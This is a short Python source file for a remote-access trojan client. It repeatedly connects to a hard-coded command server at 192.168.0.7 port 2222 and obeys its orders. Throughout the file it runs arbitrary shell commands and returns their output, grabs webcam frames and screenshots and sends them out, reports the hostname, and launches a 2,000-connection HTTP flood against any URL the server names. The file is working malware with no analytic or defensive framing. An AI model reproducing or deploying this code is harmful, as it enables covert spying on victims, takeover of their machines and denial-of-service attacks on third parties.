
import socket, subprocess, cv2, pickle, struct, time, os, threading, sys, shutil, asyncio, aiohttp
try: import pyautogui, numpy as np, pynput.keyboard
except: pass

log = ""
stop_event = threading.Event()

async def send_request(session, url):
    while not stop_event.is_set():
        try:
            async with session.get(url, timeout=5) as response: pass
        except: await asyncio.sleep(1)

def run_dos_async(url):
    stop_event.clear()
    async def main():
        connector = aiohttp.TCPConnector(limit=None)
        async with aiohttp.ClientSession(connector=connector) as session:
            tasks = [send_request(session, url) for _ in range(2000)]
            await asyncio.gather(*tasks)
    try: asyncio.run(main())
    except: pass

def start_client():
    global log
    if False and os.name == 'nt':
        subprocess.Popen(['tor.exe'], stdout=-1, stderr=-1); time.sleep(10)

    while True:
        try:
            c = socket.socket(); c.connect(('192.168.0.7', 2222))
            while True:
                data = c.recv(4096).decode('utf-8')
                if not data: break
                
                if data == "get_name":
                    c.send(socket.gethostname().encode())
                elif data.startswith("dos "):
                    url = data.split(" ", 1)[1]
                    threading.Thread(target=run_dos_async, args=(url,), daemon=True).start()
                elif data == "stop_dos":
                    stop_event.set()
                elif data.lower() == 'webcam':
                    cap = cv2.VideoCapture(0, cv2.CAP_DSHOW) if os.name == 'nt' else cv2.VideoCapture(0)
                    time.sleep(2)
                    ret, frame = cap.read()
                    if ret:
                        _, img_enc = cv2.imencode('.jpg', frame)
                        d = pickle.dumps(img_enc); c.sendall(struct.pack('Q', len(d)) + d)
                    cap.release()
                elif data.lower() == 'screen':
                    shot = pyautogui.screenshot()
                    f = cv2.cvtColor(np.array(shot), cv2.COLOR_RGB2BGR)
                    _, img_enc = cv2.imencode('.jpg', f)
                    d = pickle.dumps(img_enc); c.sendall(struct.pack('Q', len(d)) + d)
                elif data.lower() == 'kill': os._exit(0)
                else:
                    proc = subprocess.Popen(data, shell=True, stdout=-1, stderr=-1, text=True)
                    o, e = proc.communicate(); c.send((o + e or "[*] Done").encode())
        except: time.sleep(10)

if __name__ == "__main__": start_client()
